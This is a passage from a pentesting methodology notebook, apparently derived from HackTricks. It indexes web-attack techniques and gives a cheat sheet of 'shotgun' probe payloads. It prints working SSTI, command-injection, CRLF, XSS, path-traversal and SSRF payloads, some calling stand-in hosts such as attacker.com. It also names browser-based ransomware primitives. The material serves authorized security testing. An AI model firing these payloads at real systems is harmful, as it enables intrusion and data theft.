- Server/framework/CMS: exploit known per-stack primitives (Spring Actuators, Werkzeug debug console, PUT/WebDAV, framework gadgets, CMS known-exploits)
- File System Access API: enumerate/read/overwrite user-approved directory (browser-native ransomware primitive) in Chromium secure context after user gesture


## Escalation
- Edge/middleware misconfig unlocks higher-impact app-layer bugs
- Reflection bug in an SPA → origin-wide persistence via service-worker registration/importScripts, or WASM memory corruption → DOM XSS
- Installer/reinitialization → admin creation and persistent dashboard access when sessions/IDs are not rotated
- Supply-chain/identifier abuse (dependency confusion, predictable UUIDs, timing) as initial foothold before traditional bugs
- Verification-in-one-workflow-unlocks-another → session-scoped authorization state reuse (403/401 bypass)


## Bypasses
- 403/401 authorization bypasses; login bypass; rate-limit & captcha bypass; 2FA/OTP bypass
- Session-scoped authorization state reuse where one workflow's verification unlocks another resource
- Parameter pollution; Unicode normalization; proxy/WAF protections bypass
- Setup/lock-file (setupComplete) flip or bypass to re-run installers in production
- Local Network Access (Chrome 147+) considerations before relying on localhost port discovery


## Payloads
```
rg -n 'sourceMappingURL|createServerReference|Next-Action|queryHash|persistedQuery|grpc-web|protobuf|new WebSocket\(|postMessage\(' ./static ./dist ./_next ./assets
for await (const [name, handle] of dirHandle.entries()) { ... } ; handle.getFile().text() ; createWritable() (File System Access API)
create*→*Launch* JSON-RPC pair over localhost WebSocket; AdditionalJavaArguments: -XX:MaxMetaspaceSize=<tiny> -XX:OnOutOfMemoryError="<cmd>"
Installer fuzz wordlist tokens: install, setup, wizard, init, upgrade, db, config, admin
```


## Tools
- ffuf, dirsearch, wfuzz for content/installer/path discovery
- rg over ./static ./dist ./_next ./assets for sourceMappingURL|createServerReference|Next-Action|queryHash|persistedQuery|grpc-web|protobuf|new WebSocket(|postMessage(
- Burp Suite Intruder + Session Switcher for identity-differential authorization testing
- Burp Collaborator / OAST for blind SSRF & WebSocket callbacks
- Third-Party Tools and Resources catalog of web scanners/extensions; Code Review Tooling


## Notes
- This is an index/checklist page — each checkbox links to a dedicated technique page that must be read for actual exploitation detail.
- Always pull bundles+source maps first: modern builds leak Next.js Server Actions, persisted-query hashes, tRPC/gRPC paths, feature flags and role strings ideal for low-priv authorization replay.
- Installer/recovery leftovers (/install, /setup, setupadministrator.action, config/database.php) are takeover primitives, not low-value info leaks.
- Passkeys are origin-bound: attack the workflow (replay, stale/cross-device approval, session swap), not the credential secret.
- CSWSH to loopback IPC depends on browser reachability — verify Chrome version/LNA, secure context, SameSite/third-party-cookie, managed policy first.
- References cover: CurseForge WS→RCE, threat-actor admin-login installer abuse, service-worker DOM clobbering, Dashlane passkey clickjacking, browser-only ransomware via File System Access API.


## Related
- xss-cross-site-scripting/index.html
- ssrf-server-side-request-forgery
- ssti-server-side-template-injection
- sql-injection
- nosql-injection.md
- csrf-cross-site-request-forgery.md
- websocket-attacks.md
- postmessage-vulnerabilities
- cache-deception
- http-request-smuggling
- hacking-jwt-json-web-tokens.md
- xxe-xee-xml-external-entity.md
- graphql.md
- oauth-to-account-takeover.md
- saml-attacks
- 403-and-401-bypasses.md
- 2fa-bypass.md
- registration-vulnerabilities.md
- reset-password.md
- idor.md
- mass-assignment-cwe-915.md
- parameter-pollution.md
- dependency-confusion.md
- file-upload
- abusing-service-workers.md
- wasm-linear-memory-template-overwrite-xss.md
- nextjs.md
- code-review-tools.md
- sensitive-information-exfiltration.md
- burp-suite.md
- third-party-tools-and-resources.md
- pocs-and-polygloths-cheatsheet

---

<!-- card:web-vulns-list.md -->
### ▸ Web Vulns Shotgun Payloads & Differential Probes
*source: `methodology/cards/vuln/web-vulns-list.md`*

# Web Vulns Shotgun Payloads & Differential Probes

`pentesting-web/pocs-and-polygloths-cheatsheet/web-vulns-list.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/pocs-and-polygloths-cheatsheet/web-vulns-list.md)

> A cheat sheet of shotgun payloads and differential/parser-discrepancy probes to fire at reflected input to quickly reveal SSTI, command injection, CRLF/header injection, path traversal, SSRF/open-redirect, ReDoS, ESI/XSLT, XSS, and parser-mismatch bugs before pivoting to the dedicated technique.

## Fire when you see (fingerprints)
- Any endpoint that reflects user input into response body, headers, redirects, or downstream API paths
- Reflections where arithmetic/template delimiters, CRLF, or path segments might be interpreted
- Multi-component stacks (WAF + gateway + framework) that may parse bodies/headers/URLs differently
- Frontends that concatenate user-controlled route params/JSON into fetch()/XHR paths (CSPT/OSRF)
- Apps that strip ASCII then normalize (Unicode normalization surface)


## Detection
- Fire the shotgun block ({{7*7}}[7*7], sleep polyglots, CRLF Location, SSI/ESI, traversal, open-redirect, XSS polyglots) and diff responses vs baseline
- Blind SSTI/code-injection: compare numeric baseline 1337 vs error-raiser (1/0).zxy.zxy; do not count a syntax error alone as SSTI proof
- Jinja blind error oracle true/false pair: {{ 1 / (1 == 1) }} renders vs {{ 1 / (1 == 2) }} divides by zero; compare status/length/headers/URL/time over alternating requests + second independent pair + cache-buster
- Unicode normalization canaries: %e2%84%aa (Kelvin K), %ef%bc%87 / %ef%bc%82 (fullwidth quotes) - watch if they mutate to K/'/"
- URL parser discrepancy probes for open-redirect/SSRF allowlists
- Cookie prefix-confusion probes (browser vs backend parser)
- Desync canaries (Host : spaced, multiline Content-Length, TRACE)
- CSPT/JSON gadget probes in route params and uploaded JSON
- Content-Type/body-parser differential: replay same field as form-urlencoded, JSON, multipart; NUL-adjacent JSON member canary; duplicate multipart boundary params


## Exploitation
- SSTI/code injection -> pivot to SSTI page once engine identified
- CRLF/header injection -> response splitting (inject Location/Content-Type/full fake HTTP response + <script>)
- LFI/path traversal (/etc/passwd, ../../../../etc/hosts, backslash and Windows variants, /proc/self/environ)
- SSRF/RFI (http://<collaborator>/mal.php, \\<collaborator>\mal.php)
- Open redirect (www.whitelisted.com.evil.com, //google.com, javascript:alert(1))
- ReDoS catastrophic backtracking ((\w*)+$, ([a-zA-Z]+)*$, ((a+)+)+$)
- SSI/ESI/XSLT injection (<!--#exec cmd="ls"-->, <esi:include>, <esi:assign>/<esi:vars> for Chrome XSS-filter bypass, xsl:value-of system-property)
- XSS (polyglot payloads, SVG <use href=data: ...onerror> when img/onerror filtered)
- CSPT -> OSRF / cache-deception chains; JSON/WEBP polyglot gadget when upload does naive magic-byte validation but frontend later JSON.parse()s it
- HTTP desync when front-end/back-end disagree on header parsing


## Escalation
- SSTI canary -> engine-specific RCE (SSTI page)
- CSPT -> cache deception (../../../v1/token.css caches authenticated JSON under static-looking suffix)
- Body-parser differential: if edge blocks baseline marker but forwards malformed version and origin still extracts marker -> WAF bypass
- Cookie prefix confusion -> __Host- cookie override / cookie injection


## Bypasses
- Unicode-after-filter: dangerous char appears only after NFKC/NFKD normalization (Kelvin sign, fullwidth quotes)
- URL allowlist bypass: <allowed>[@<attacker> ('[' in userinfo effective vs Spring validation), <allowed>:443\@<attacker>, [::1]@[::1]@<attacker>, %09/%0d%0a/%E2%80%A8/%E2%80%A9 separators before a second parser
- Cookie prefix check bypass: leading Unicode whitespace (U+2000) before __Host-name normalizes server-side; legacy $Version=1 splits one cookie into multiple logical cookies on some Java stacks
- Body parser differential: omit Content-Type, swap form-urlencoded->multipart, RFC 2231 boundary*0=/boundary*1= continuations, NUL byte adjacent to JSON member name, duplicate/ambiguous multipart boundary params
- XSS filter bypass via SVG <use> + data: URL when classic img/onerror filtered; ESI var-assembly to reconstruct 'script'


## Payloads
```
{{7*7}}[7*7]  and  {{7*7}}${7*7}<%= 7*7 %>${{7*7}}#{7*7}${{<%[%'"}}%\
1;sleep${IFS}9;#  /  /*$(sleep 5)`sleep 5`*/-sleep(5)-'... (command-injection polyglot)
%0d%0aLocation:%20http://attacker.com  (CRLF)
'"><img src=x onerror=alert(1) />  and large XSS polyglot (-->'"/></sCript><deTailS open x=">" ontoggle=(confirm)``>)
../../../../../../etc/hosts , /proc/self/environ , C:/windows/system32/drivers/etc/hosts
(1/0).zxy.zxy  ;  {{ 1 / (1 == 1) }} vs {{ 1 / (1 == 2) }}
%e2%84%aa %ef%bc%87 %ef%bc%82  (Unicode normalization)
<allowed>[@<attacker> ; <attacker>%E2%80%A8<allowed>
{"probe"\x00:"CANARY"} (raw NUL) ; multipart boundary="x",boundary=y
<svg><use href="data:image/svg+xml,<svg id='x'...><image href='1' onerror='alert(1)'/></svg>#x" />
../../admin/users ; ..%2f..%2fadmin/users ; ..;/..;/admin/users ; ../../../v1/token.css ; {"aaa":"WEBP","_id":"../../../../CSPT?"}
```


## Tools
- Burp (raw request editor to preserve exact bytes)
- Collaborator / OOB callback host
- cache-busting (#fragment, ?r=)


## Notes
- Treat canaries as triage, not proof: a syntax error alone is not SSTI; 200 OK alone does not prove a field was extracted - verify server-side state/echo
- Confirm browser support for SVG/data: XSS probe in isolated profile before claiming exploitable
- Parser-differential body fuzzing found real JSON/XML/multipart disagreements across major WAF/framework combos (WAFFLED)
- Test only authorized systems - parser errors can cause availability problems


## Related
- ssti-server-side-template-injection/README.md
- unicode-injection/unicode-normalization.md
- ssrf-server-side-request-forgery/url-format-bypass.md
- hacking-with-cookies/README.md
- http-request-smuggling/README.md
- client-side-path-traversal.md
- cache-deception/README.md
- proxy-waf-protections-bypass.md
- cross-site-scripting cheat sheet

---

